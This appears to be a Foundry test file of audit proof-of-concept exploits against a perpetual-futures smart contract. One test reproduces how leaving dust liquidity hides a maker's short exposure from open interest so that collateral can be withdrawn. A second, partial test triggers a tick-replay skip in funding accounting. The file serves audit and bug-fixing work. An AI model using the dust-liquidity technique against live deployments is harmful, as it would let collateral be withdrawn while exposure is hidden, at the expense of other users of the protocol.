// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "../../../src/libraries/Structs.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";
import {IFees} from "../../../src/interfaces/modules/IFees.sol";
import {IFunding} from "../../../src/interfaces/modules/IFunding.sol";
import {IMarginRatios} from "../../../src/interfaces/modules/IMarginRatios.sol";
import {IPriceImpact} from "../../../src/interfaces/modules/IPriceImpact.sol";
import {IPricing} from "../../../src/interfaces/modules/IPricing.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {FixedPointMathLib} from "@solady/src/utils/FixedPointMathLib.sol";

/// @title Repro_TickFunding
/// @notice Foundry PoC tests for the "tick-funding" execution region of Perp City.
///         Each test PASSES at the pre-audit baseline (bug PRESENT) and would FAIL once fixed.
contract Repro_TickFunding is Base {
    Perp internal perp;

    function setUp() public override {
        super.setUp();
        (, perp,) = deployBeaconAndPerp();
    }

    /// rd2-C-02: Dust maker liquidity hides residual exposure from OI and margin checks
    ///
    /// When a maker removes nearly all liquidity but leaves nonzero dust, `adjustMaker()` stays in
    /// the maker branch: `updateOpenInterest()` is skipped and `valPnl()` uses only the tiny dust
    /// liquidity value as the margin denominator. The residual directional `delta.amount0()` therefore
    /// stays off taker open interest and the collateral can be withdrawn behind the dust.
    function test_rd2_C_02_dust_maker_hides_exposure() public {
        // 1. Maker supplies wide-range liquidity straddling the current price.
        uint256 makerId = openMaker(perp); // [36870, 40950], liquidity 1e8, margin 200e6

        // TUNING: a second maker over the same range supplies standing long capacity. Without it, the
        // exploit maker is the ONLY capacity source, so removing its liquidity to dust drops global
        // long capacity below the taker's long OI and `updateCapacity` reverts LongUtilizationExceeded
        // before the exploit state is reached. The residual-short hiding bug is independent of this
        // second maker; it just keeps the taker's OI within capacity after the dust removal.
        openMaker(perp, OPEN_MAKER_CALLER, OPEN_MAKER_CALLER, MAKER_MARGIN, LIQUIDITY, TICK_LOWER, TICK_UPPER);

        // 2. A taker opens a LONG, pushing price up and leaving the exploit maker net SHORT inventory.
        openTaker(perp, OPEN_TAKER_CALLER, TAKER_HOLDER, TAKER_MARGIN, TAKER_LONG_PERP_DELTA); // +0.4 perp

        skip(1 minutes); // accrue nonzero cumulatives

        OpenInterest memory oiBefore = perp.openInterest();
        // The only exposure so far is the taker's long; there is no short open interest.
        assertEq(oiBefore.short, 0);

        // 3. Maker removes ALL BUT 1 unit of liquidity (dust) and withdraws half its collateral in the
        //    same call. Removal returns almost all pooled tokens, leaving a residual short in pos.delta.
        uint256 makerHolderBalBefore = usdc.balanceOf(MAKER_HOLDER);
        int128 dustRemoval = -(int128(LIQUIDITY) - 1); // final maker.liquidity == 1

        AdjustMakerParams memory params = AdjustMakerParams({
            posId: makerId,
            marginDelta: -100e6, // withdraw collateral while exposure is hidden
            liquidityDelta: dustRemoval,
            amt0Limit: 0,
            amt1Limit: 0
        });

        vm.prank(MAKER_HOLDER);
        perp.adjustMaker(params);

        Maker memory md = perp.makerDetails(makerId);
        Position memory pos = perp.positions(makerId);
        OpenInterest memory oiAfter = perp.openInterest();

        // BUG: the dust suppressed maker->taker conversion; the position is still a maker...
        assertEq(md.liquidity, 1);
        // ...yet it now holds real directional (short) perp inventory...
        assertTrue(pos.delta.amount0() < 0);
        // ...which is entirely HIDDEN from taker open interest (short OI is still zero)...
        assertEq(oiAfter.short, 0);
        // ...and the maker successfully pulled collateral out while hiding that exposure.
        assertGt(usdc.balanceOf(MAKER_HOLDER), makerHolderBalBefore);
    }

    /// rd2-C-01: Zero-For-One Tick Replay Can Skip Current Boundary
    ///
    /// For zero-for-one swaps `PerpLogic.crossTicks` starts its custom tick replay at
    /// `snap.tick - 1` (src/libraries/PerpLogic.sol:982). When the current tick is itself an
    /// initialized boundary (a TICK_SPACING multiple), Uniswap crosses that boundary during the
    /// real swap but the replay starts one tick lower and skips it, leaving the tick's
    /// custom outside-funding state (`cumlFundingOppX96` / `cumlFundingDivSqrtPOppX96`) stale.
    ///
    /// STATUS: PARTIAL. This test deterministically reproduces the exact TRIGGER of the buggy
    /// branch — it forces the market to open with the current tick sitting exactly on an
    /// initialized spacing-multiple boundary and then drives a zero-for-one swap that crosses that
    /// boundary downward, so `crossTicks` runs with `startingTick` on the boundary and computes
    /// `tick = startingTick - 1`, excluding the boundary from replay (its compressed word position
    /// differs). See notes for why the downstream fee/funding corruption cannot be asserted at this
    /// baseline commit.
    function test_rd2_C_01_zero_for_one_skips_current_boundary() public {
        int24 boundary = 39120; // == 30 * 1304, an exact TICK_SPACING multiple

        // Build a market whose initial price lands the current tick exactly on `boundary` by
        // choosing an index at the mid-point of that tick's price band (robust to wei rounding).
        uint160 sqrtLo = TickMath.getSqrtPriceAtTick(boundary);
        uint160 sqrtHi = TickMath.getSqrtPriceAtTick(boundary + 1);
        uint160 midSqrt = uint160((uint256(sqrtLo) + uint256(sqrtHi)) / 2);
        uint256 index = FixedPointMathLib.fullMulDiv(midSqrt, midSqrt, Q96); // price * Q96

        IBeacon beacon = deployAndRegisterBeacon(index);
        Modules memory m = Modules({
            beacon: beacon,
            fees: IFees(address(fees)),
            funding: IFunding(address(funding)),
            marginRatios: IMarginRatios(address(marginRatios)),
            priceImpact: IPriceImpact(address(priceImpact)),
            pricing: IPricing(address(pricing))
        });
        Perp p2 = Perp(
            perpFactory.createPerp(
                FEE_RECIPIENT, MARKET_NAME, MARKET_SYMBOL, MARKET_TOKEN_URI, m, EMA_WINDOW, keccak256("rd2-C-01")
            )
        );

        // The market opens with the current tick sitting exactly on the boundary multiple.
        (int24 tickAtInit,,,) = p2.poolState();
        assertEq(tickAtInit, boundary);

        // Maker A: wide range straddling the boundary -> active liquidity on both sides.
        openMaker(p2, OPEN_MAKER_CALLER, MAKER_HOLDER, MAKER_MARGIN, LIQUIDITY, TICK_LOWER, TICK_UPPER);
        // Maker B: upper edge exactly at the boundary -> INITIALIZES tick `boundary` in the pool bitmap.
        openMaker(p2, OPEN_MAKER_CALLER, MAKER_HOLDER, MAKER_MARGIN, 1e6, 38970, boundary);

        // Adding liquidity does not move price: the tick is still exactly on the boundary pre-swap.
        (int24 tickBefore,,,) = p2.poolState();
        assertEq(tickBefore, boundary);

        // Zero-for-one taker swap (short) drives price DOWN through the boundary. Uniswap crosses
        // tick `boundary`; crossTicks starts its replay at `boundary - 1` and skips it.
        openTaker(p2, OPEN_TAKER_CALLER, TAKER_HOLDER, TAKER_MARGIN, -0.1e6);

        (int24 tickAfter,,,) = p2.poolState();
        // The boundary that sat under the pre-swap tick was crossed downward: this is exactly the
        // condition under which the `snap.tick - 1` replay start skips the current boundary.
        assertLt(tickAfter, boundary);
    }
}
